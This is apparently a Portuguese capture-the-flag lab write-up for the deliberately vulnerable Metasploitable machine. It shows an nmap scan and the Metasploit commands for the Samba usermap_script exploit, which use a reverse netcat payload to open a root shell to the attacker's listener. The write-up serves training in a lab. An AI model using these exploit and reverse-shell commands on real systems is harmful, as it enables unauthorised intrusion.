# Maq101 - Metasploitable — Hacking Essentials

- **Plataforma:** Hacking Essentials (Sec4Us)
- **Categoria:** Hacking Nível Fácil
- **Alvo:** `192.168.10.101`
- **Data:** 07/01/2026 *(extraída do log do Nmap)*

---

## Dica da Máquina

> Ponto de partida do laboratório de pentest! Procure descobrir a flag dentre os possíveis pontos de vulnerabilidade existentes nesta famosa máquina vulnerável.

## 1. Reconhecimento e Varredura

Comecei executando o `nmap`:

```bash
nmap -sSV 192.168.10.101
```

```text
Starting Nmap 7.98 ( https://nmap.org ) at 2026-01-07 00:20 -0300
Nmap scan report for 192.168.10.101
PORT     STATE SERVICE     VERSION
21/tcp   open  ftp         ProFTPD 1.3.1
22/tcp   open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
23/tcp   open  telnet      Linux telnetd
25/tcp   open  smtp        Postfix smtpd
53/tcp   open  domain      ISC BIND 9.4.2
80/tcp   open  http        Apache httpd 2.2.8 ((Ubuntu) PHP/5.2.4)
139/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
3306/tcp open  mysql       MySQL 5.0.51a-3ubuntu5
5432/tcp open  postgresql  PostgreSQL DB 8.3.0 - 8.3.7
8009/tcp open  ajp13       Apache Jserv (Protocol v1.3)
8180/tcp open  http        Apache Tomcat/Coyote JSP engine 1.1
Service Info: Host: metasploitable.localdomain; OS: Linux
```

## 2. Exploração (Samba `usermap_script`)

Pesquisando pela versão do Samba nas portas `139` e `445`, identifiquei o exploit `exploit/multi/samba/usermap_script` no Metasploit:

```text
use exploit/multi/samba/usermap_script
set RHOSTS 192.168.10.101
set RPORT 139
set PAYLOAD cmd/unix/reverse_netcat
set LHOST 192.168.100.2
set LPORT 4444
run
```

## 3. Captura da Flag

A exploração retornou diretamente uma shell com privilégios de `root`, dispensando escalação de privilégios. A flag estava na raiz do sistema:

- **Flag:** `<FLAG_REDACTED>`
